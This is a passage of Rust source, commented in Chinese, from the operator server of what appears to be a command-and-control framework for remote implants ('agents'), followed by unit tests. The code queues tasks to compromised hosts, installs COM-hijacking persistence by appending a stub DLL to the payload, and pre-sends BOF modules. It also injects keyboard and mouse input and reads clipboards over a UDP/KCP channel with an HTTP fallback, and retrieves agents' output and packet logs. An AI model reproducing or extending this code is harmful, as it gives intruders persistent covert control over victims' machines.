            return Err(ToolError::not_found(format!("agent {agent_hex} 不存在")));
        }

        let requested = n
            .unwrap_or_else(|| u64::try_from(DEFAULT_RING_FRAMES).unwrap_or(u64::MAX))
            .min(u64::try_from(MAX_RING_FRAMES).unwrap_or(u64::MAX));
        let n = u8::try_from(requested).unwrap_or(u8::MAX);

        let frames = self.agents.packet_ring_snapshot(agent_id, n).await;
        let frames = frames
            .iter()
            .map(|frame| AgentPacketRingFrame {
                direction: frame.direction.as_str(),
                seq: frame.seq,
                // 旧端点用小写十六进制；排障时贴进 Wireshark 不用再转大小写。
                bytes_hex: bytes_to_hex(&frame.bytes),
            })
            .collect();

        Ok(AgentPacketRing { agent_id: agent_hex, n, frames })
    }

    /// COM 劫持（method 7）安装时，把 master 端的 stub DLL 追加到 payload 尾部：
    /// `[len u32 LE][dll bytes]`。agent 不再内嵌这个 DLL。
    fn append_com_stub_if_needed(
        command_id: u32,
        mut payload: Vec<u8>,
    ) -> Result<Vec<u8>, ToolError> {
        const COM_HIJACK_METHOD: u32 = 7;
        const PERSIST_INSTALL: u32 = 0;
        const COM_STUB_DLL: &[u8] = include_bytes!("../../../assets/com_stub.dll");
        if command_id != u32::from(DemonCommand::CommandPersist) || payload.len() < 8 {
            return Ok(payload);
        }
        let method = u32::from_le_bytes([payload[0], payload[1], payload[2], payload[3]]);
        let op = u32::from_le_bytes([payload[4], payload[5], payload[6], payload[7]]);
        if method != COM_HIJACK_METHOD || op != PERSIST_INSTALL {
            return Ok(payload);
        }
        payload.extend_from_slice(&(COM_STUB_DLL.len() as u32).to_le_bytes());
        payload.extend_from_slice(COM_STUB_DLL);
        Ok(payload)
    }

    /// 在发送依赖 BOF 资产命令前，确保对应资产已排到该 agent 的 HTTP 队列前面。
    async fn ensure_specter_asset(
        &self,
        agent_id: u32,
        process_pid: u32,
        command_id: u32,
    ) -> Result<(), ToolError> {
        let assets = super::asset_library::preload_assets(command_id);
        if assets.is_empty() {
            return Ok(());
        }
        for asset in assets {
            let id = sha256_id(asset.bytes);
            let key = (agent_id, process_pid, asset.name);
            {
                let sent = SENT_ASSETS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
                if sent.get(&key) == Some(&id) {
                    continue;
                }
            }
            let payload = encode_put(asset.name, asset.bytes).map_err(|error| {
                ToolError::api(AGENT_TASK_FAILED, format!("BOF 资产编码失败：{error}"))
            })?;
            enqueue_raw_command_via_http(
                self,
                agent_id,
                u32::from(DemonCommand::CommandAsset),
                &format!("asset {}", asset.name),
                payload,
            )
            .await?;
            let mut sent = SENT_ASSETS.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
            sent.insert(key, id);
        }
        Ok(())
    }

    /// 直接按原始二进制载荷把一条 agent 任务入队（零 Base64，供 Tauri 2 二进制 IPC 调用）。
    ///
    /// 2600（输入批次）与 2610（剪贴板）在入队前用 `red_cell_common` 原生编解码器校验；
    /// 2590（屏幕流启停）在入队前复位 `FrameSink` 重组器，语义与 `execute_agent_task` 一致。
    pub async fn agent_send_raw(
        &self,
        agent_id: &str,
        command_id: u32,
        command_line: &str,
        payload: Vec<u8>,
    ) -> Result<AgentSendRawResult, ToolError> {
        let parsed_agent_id = parse_agent_or_invalid(agent_id)?;
        let agent = self
            .agents
            .get(parsed_agent_id)
            .await
            .ok_or_else(|| ToolError::not_found(format!("agent `{agent_id}` 不存在")))?;
        let process_pid = agent.process_pid;

        // 持久化名称 spec 只对 Specter 生效；Phantom/Archon 的同号命令不使用这套 TLV。
        let is_specter = self.agents.agent_kind(parsed_agent_id).await == Some(AgentKind::Specter);
        let payload = if is_specter {
            super::persist_names::append_persist_names_if_needed(
                parsed_agent_id,
                command_id,
                payload,
            )
        } else {
            payload
        };
        // COM 劫持安装：追加 master 端的 stub DLL（agent 内不再携带该资产）。
        let payload = Self::append_com_stub_if_needed(command_id, payload)?;
        // 非实时命令在入队前先下发其 BOF 资产；实时 KCP 的输入/剪贴板走原生路径，
        // 只有回落到 HTTP 队列时才需要预下发。
        if is_specter
            && command_id != u32::from(DemonCommand::CommandInput)
            && command_id != u32::from(DemonCommand::CommandClipboard)
        {
            self.ensure_specter_asset(parsed_agent_id, process_pid, command_id).await?;
        }

        if command_id == u32::from(DemonCommand::CommandInput) {
            red_cell_common::input::decode(&payload).map_err(|error| {
                ToolError::invalid(format!("2600 输入批次二进制载荷无效：{error}"))
            })?;
            // 优先走实时 UDP/KCP 通道直传 Specter（延迟从 ~300 ms 降至 ~10 ms），
            // UDP 未建链或满载时无缝回落下面的 HTTP 任务队列。
            match self.screen.try_enqueue_kcp_downlink(
                parsed_agent_id,
                smartlink_core::screen_udp_kcp_dispatch::KCP_CHAN_SCREEN_INPUT,
                0,
                payload,
            ) {
                Ok(()) => {
                    return Ok(AgentSendRawResult {
                        task_id: UDP_KCP_INPUT_TASK_ID.to_owned(),
                        queued_jobs: 1,
                        transport: Some(UDP_KCP_TRANSPORT),
                    });
                }
                Err(returned_payload) => {
                    if is_specter {
                        self.ensure_specter_asset(parsed_agent_id, process_pid, command_id).await?;
                    }
                    return enqueue_raw_command_via_http(
                        self,
                        parsed_agent_id,
                        command_id,
                        command_line,
                        returned_payload,
                    )
                    .await;
                }
            }
        } else if command_id == u32::from(DemonCommand::CommandClipboard) {
            red_cell_common::clipboard::decode_request(&payload).map_err(|error| {
                ToolError::invalid(format!("2610 剪贴板二进制载荷无效：{error}"))
            })?;
            // 屏幕 UDP/KCP 已建链时优先直传 2610 剪贴板，消除 HTTP 轮询往返延迟；失败自动回落 HTTP。
            match self.screen.try_enqueue_kcp_downlink(
                parsed_agent_id,
                smartlink_core::screen_udp_kcp_dispatch::KCP_CHAN_CLIPBOARD,
                0,
                payload,
            ) {
                Ok(()) => {
                    return Ok(AgentSendRawResult {
                        task_id: UDP_KCP_CLIPBOARD_TASK_ID.to_owned(),
                        queued_jobs: 1,
                        transport: Some(UDP_KCP_TRANSPORT),
                    });
                }
                Err(returned_payload) => {
                    if is_specter {
                        self.ensure_specter_asset(parsed_agent_id, process_pid, command_id).await?;
                    }
                    return enqueue_raw_command_via_http(
                        self,
                        parsed_agent_id,
                        command_id,
                        command_line,
                        returned_payload,
                    )
                    .await;
                }
            }
        }

        enqueue_raw_command_via_http(self, parsed_agent_id, command_id, command_line, payload).await
    }
}

/// 原始二进制命令的兼容入口：保留 `Value` 契约给 `Core::enqueue_raw_agent_command`。
pub(crate) async fn enqueue_raw_command(
    core: &Core,
    agent_id: &str,
    command_id: u32,
    command_line: &str,
    payload: Vec<u8>,
) -> Result<Value, ToolError> {
    let result = core.agent_send_raw(agent_id, command_id, command_line, payload).await?;
    serialize_result(&result)
}

/// 向 agent 下发命令；`wait=true` 时轮询到输出或超时。
///
/// 返回形状：`{task_id, queued_jobs}`；`wait=true` 时追加
/// `{output, error, completed}`。超时不算失败，用 `completed=false` 表达，
/// 调用方可以拿 `task_id` 继续查 `task_status`。
pub(super) async fn exec(
    core: &Core,
    agent_id: &str,
    command: &str,
    command_id: Option<&str>,
    wait: bool,
    timeout_secs: u64,
) -> Result<Value, ToolError> {
    let result = core.agent_exec(agent_id, command, command_id, wait, timeout_secs).await?;
    serialize_result(&result)
}

/// 返回单个 agent 的详情。
pub(super) async fn show(core: &Core, agent_id: &str) -> Result<Value, ToolError> {
    let record = core.agent_show(agent_id).await?;
    serialize_result(&record)
}

/// 返回任务派发上下文。
pub(super) async fn task_status(
    core: &Core,
    agent_id: &str,
    task_id: &str,
) -> Result<Value, ToolError> {
    let status = core.agent_task_status(agent_id, task_id).await?;
    serialize_result(&status)
}

/// 返回全部 agent 记录的数组。
pub(super) async fn list(core: &Core) -> Result<Value, ToolError> {
    let entries = core.agent_list().await?;
    serialize_result(&entries)
}

/// 按模式注销 agent。
pub(super) async fn kill(
    core: &Core,
    agent_id: &str,
    mode: AgentKillMode,
) -> Result<Value, ToolError> {
    let result = core.agent_kill(agent_id, mode).await?;
    serialize_result(&result)
}

/// 解析终止模式，语义与 Tauri 薄壳 `parse_kill_mode` 保持一致。
///
/// 具体规则收口在 [`AgentKillMode::parse`]，避免工具层与派发层出现两份口径。
#[cfg(test)]
fn parse_kill_mode(mode: Option<&str>, force: Option<bool>) -> Result<AgentKillMode, ToolError> {
    AgentKillMode::parse(mode, force)
}

/// 任务体扩展字段里结构化参数键，与旧前端 `Args` 字段保持一致。
const TASK_ARGS_KEY: &str = "Args";

/// 解析 `agent.task` 的任务体。
///
/// 标量归一化与必填校验收口在 [`parse_agent_task_info`]；空 `TaskID`
/// 在这里按旧行为补成服务端任务号（与 `next_task_id()` 一致）。
fn parse_task_info(params: &Value) -> Result<AgentTaskInfo, ToolError> {
    let mut info = parse_agent_task_info(params)?;
    if info.task_id.trim().is_empty() {
        info.task_id = next_task_id();
    }
    Ok(info)
}

/// 强类型入口：把完整任务体入队；空任务号由这里补号。
pub(super) async fn task_typed(core: &Core, mut info: AgentTaskInfo) -> Result<Value, ToolError> {
    if info.task_id.trim().is_empty() {
        info.task_id = next_task_id();
    }
    let result = core.agent_task(info).await?;
    serialize_result(&result)
}

/// 强类型入口：读取某台 agent 已落库的回连输出。
pub(super) async fn output_typed(
    core: &Core,
    agent_id: &str,
    since: Option<i64>,
) -> Result<Value, ToolError> {
    let agent_hex = demon_id_hex(parse_agent_or_invalid(agent_id)?);
    let page = core.agent_output(&agent_hex, since).await?;
    serialize_result(&page)
}

/// 强类型入口：读取某台 agent 最近的收发原始帧。
pub(super) async fn packet_ring_typed(
    core: &Core,
    agent_id: &str,
    n: Option<u64>,
) -> Result<Value, ToolError> {
    let agent_hex = demon_id_hex(parse_agent_or_invalid(agent_id)?);
    let ring = core.agent_packet_ring(&agent_hex, n).await?;
    serialize_result(&ring)
}
#[cfg(test)]
mod tests {
    use serde_json::{Value, json};

    use super::{
        AgentExecResult, AgentExecWaitResult, AgentKillResult, AgentSendRawResult, Core,
        parse_kill_mode, parse_task_info,
    };

    /// 平铺任务体：空 `TaskID` 补号，三段式字段原样保留。
    #[test]
    fn task_body_is_parsed_and_task_id_filled() {
        let info = parse_task_info(&json!({
            "TaskID": "",
            "CommandID": "15",
            "CommandLine": "ls .",
            "DemonID": "0000002A",
            "Command": "fs",
            "SubCommand": "dir",
            "Arguments": ".;false;false;false"
        }))
        .unwrap();

        assert_eq!(info.command_id, "15");
        assert_eq!(info.command.as_deref(), Some("fs"));
        assert_eq!(info.sub_command.as_deref(), Some("dir"));
        assert_eq!(info.arguments.as_deref(), Some(".;false;false;false"));
        assert_eq!(info.task_id.len(), 8, "TaskID 应补成 8 位十六进制");
    }

    /// 缺关键字段时在入队前就报参数错误。
    #[test]
    fn task_body_requires_demon_and_command_id() {
        let error = parse_task_info(&json!({ "CommandID": "15" })).unwrap_err();
        assert!(error.to_string().contains("DemonID"));

        let error = parse_task_info(&json!({ "DemonID": "0000002A" })).unwrap_err();
        assert!(error.to_string().contains("CommandID"));
    }

    /// 脚本调用常把 `DemonID` / `CommandID` 写成数字，归一后应正常解析。
    #[test]
    fn numeric_scalar_fields_are_coerced() {
        let info = parse_task_info(&json!({ "DemonID": 42, "CommandID": 4112 })).unwrap();
        assert_eq!(info.demon_id, "42");
        assert_eq!(info.command_id, "4112");
        assert_eq!(info.command_line, "");
    }

    /// 历史包裹形态 `{"task": {...}}` 也接受。
    #[test]
    fn nested_task_object_is_accepted() {
        let info = parse_task_info(&json!({
            "task": {
                "CommandID": "2510",
                "DemonID": "2A",
                "CommandLine": "screenshot"
            }
        }))
        .unwrap();

        assert_eq!(info.command_id, "2510");
        assert_eq!(info.demon_id, "2A");
    }

    /// `agent.kill` 的 mode 解析：显式值优先，空串 / 缺省回落 `force` 开关。
    ///
    /// 与 Tauri 薄壳 `master/src-tauri/src/commands/agents.rs` 的旧实现保持
    /// 同语义，避免同一条命令在两个入口得到不同的终止强度。
    #[test]
    fn kill_mode_prefers_explicit_value() {
        let cases = [
            (Some("graceful"), Some(true), "graceful", "显式值优先于 force"),
            (Some("FORCE"), None, "force", "大小写不敏感"),
            (Some(" Deregister "), None, "deregister", "两侧空白被去掉"),
            (None, Some(true), "force", "缺省 mode 看 force"),
            (Some(""), Some(true), "force", "空串等价于缺省"),
            (None, None, "graceful", "两者都没有按 graceful"),
            (None, Some(false), "graceful", "force=false 不升级"),
        ];

        for (mode, force, expected, label) in cases {
            let resolved = parse_kill_mode(mode, force)
                .unwrap_or_else(|error| panic!("{label}：意外报错 {error:?}"));
            assert_eq!(resolved.as_str(), expected, "{label}");
        }
    }

    /// 不认识的 mode 必须当场报参数错误，不能静默降级成更危险的动作。
    #[test]
    fn kill_mode_rejects_unknown_value() {
        let error = parse_kill_mode(Some("nuke"), None).expect_err("未知 mode 必须报错");
        assert_eq!(error.code, "INVALID_ARGS");
        assert!(error.message.contains("nuke"), "错误说明必须带原值：{}", error.message);
    }

    /// `agent.exec` 回执：非等待路径只有两个键，等待路径摊平 output/error/completed。
    #[test]
    fn exec_result_keeps_queued_and_wait_shapes() {
        let queued = AgentExecResult { task_id: "00000001".to_owned(), queued_jobs: 1, wait: None };
        assert_eq!(
            serde_json::to_value(&queued).unwrap(),
            json!({ "task_id": "00000001", "queued_jobs": 1 })
        );

        let waited = AgentExecResult {
            task_id: "00000001".to_owned(),
            queued_jobs: 1,
            wait: Some(AgentExecWaitResult {
                output: "ok".to_owned(),
                error: None,
                completed: true,
            }),
        };
        let value = serde_json::to_value(&waited).unwrap();
        assert_eq!(value["output"], json!("ok"));
        assert_eq!(value["error"], Value::Null);
        assert_eq!(value["completed"], json!(true));
    }

    /// `agent.kill` 回执：各模式只序列化本模式实际发生的字段。
    #[test]
    fn kill_result_omits_fields_by_mode() {
        let graceful = AgentKillResult {
            agent_id: "0000002A".to_owned(),
            mode: "graceful",
            task_id: Some("00000001".to_owned()),
            queued_jobs: Some(1),
            removed: None,
        };
        let value = serde_json::to_value(&graceful).unwrap();
        assert_eq!(value["task_id"], json!("00000001"));
        assert!(value.get("removed").is_none(), "graceful 不应出现 removed");

        let deregister = AgentKillResult {
            agent_id: "0000002A".to_owned(),
            mode: "deregister",
            task_id: None,
            queued_jobs: None,
            removed: Some(true),
        };
        let value = serde_json::to_value(&deregister).unwrap();
        assert!(value.get("task_id").is_none(), "deregister 不应出现 task_id");
        assert!(value.get("queued_jobs").is_none(), "deregister 不应出现 queued_jobs");
        assert_eq!(value["removed"], json!(true));
    }

    /// 原始二进制回执：UDP 直传带 transport，HTTP 回落不带该键。
    #[test]
    fn send_raw_result_transport_is_optional() {
        let udp = AgentSendRawResult {
            task_id: "udp-kcp".to_owned(),
            queued_jobs: 1,
            transport: Some("udp-kcp"),
        };
        assert_eq!(serde_json::to_value(&udp).unwrap()["transport"], json!("udp-kcp"));

        let http =
            AgentSendRawResult { task_id: "00000001".to_owned(), queued_jobs: 1, transport: None };
        let value = serde_json::to_value(&http).unwrap();
        assert!(value.get("transport").is_none(), "HTTP 路径不应出现 transport");
    }

    /// 结构化扩展任务体：`subCommand` / `arguments` / `args` 各归其位。
    #[test]
    fn exec_task_info_maps_structured_fields() {
        let info = Core::build_agent_exec_task_info(
            "0000002A",
            "dir",
            "15",
            Some("dir".to_owned()),
            Some(json!(".;false;false;false")),
            Some(json!({ "a": 1 })),
        )
        .unwrap();
        assert_eq!(info.task_id.len(), 8, "TaskID 应补成 8 位十六进制");
        assert_eq!(info.demon_id, "0000002A");
        assert_eq!(info.command_id, "15");
        assert_eq!(info.sub_command.as_deref(), Some("dir"));
        assert_eq!(info.arguments.as_deref(), Some(".;false;false;false"));
        assert_eq!(info.extra.get("Args"), Some(&json!({ "a": 1 })));
    }

    /// `arguments` 必须是字符串；非字符串在入队前就报参数错误。
    #[test]
    fn exec_task_info_rejects_non_string_arguments() {
        let error =
            Core::build_agent_exec_task_info("0000002A", "dir", "15", None, Some(json!(7)), None)
                .unwrap_err();
        assert_eq!(error.code, "INVALID_ARGS");
        assert!(error.message.contains("agent.task"), "错误说明应带命令上下文：{}", error.message);
    }

    /// 空运行时强类型列表返回空数组。
    #[tokio::test]
    async fn agent_list_is_empty_on_fresh_core() {
        let core = Core::new_for_test().await;
        let entries = core.agent_list().await.expect("空运行时列表必须成功");
        assert!(entries.is_empty());
    }

    /// `agent.show` 对非法 id 报参数错误，对不存在的 agent 报 not_found。
    #[tokio::test]
    async fn agent_show_validates_id_and_reports_missing() {
        let core = Core::new_for_test().await;

        let error = core.agent_show("zz").await.expect_err("非法 id 必须报错");
        assert_eq!(error.code, "INVALID_ARGS");

        let error = core.agent_show("0000002A").await.expect_err("不存在的 agent 必须报错");
        assert_eq!(error.code, "NOT_FOUND");
        assert!(error.message.contains("0000002A"), "错误说明必须带归一化 id：{}", error.message);
    }

    /// `agent.task_status` 缺 task_id 报参数错误，找不到上下文报 not_found。
    #[tokio::test]
    async fn agent_task_status_reports_missing_context() {
        let core = Core::new_for_test().await;

        let error =
            core.agent_task_status("0000002A", "  ").await.expect_err("空 task_id 必须报错");
        assert_eq!(error.code, "INVALID_ARGS");

        let error = core
            .agent_task_status("0000002A", "00000001")
            .await
            .expect_err("不存在的上下文必须报错");
        assert_eq!(error.code, "NOT_FOUND");
    }

    /// `agent.output` / `agent.packet_ring` 对不存在的 agent 报 not_found。
    #[tokio::test]
    async fn agent_read_commands_report_missing_agent() {
        let core = Core::new_for_test().await;

        let error = core.agent_output("0000002A", None).await.expect_err("不存在的 agent 必须报错");
        assert_eq!(error.code, "NOT_FOUND");

        let error =
            core.agent_packet_ring("0000002A", None).await.expect_err("不存在的 agent 必须报错");
        assert_eq!(error.code, "NOT_FOUND");
    }
}
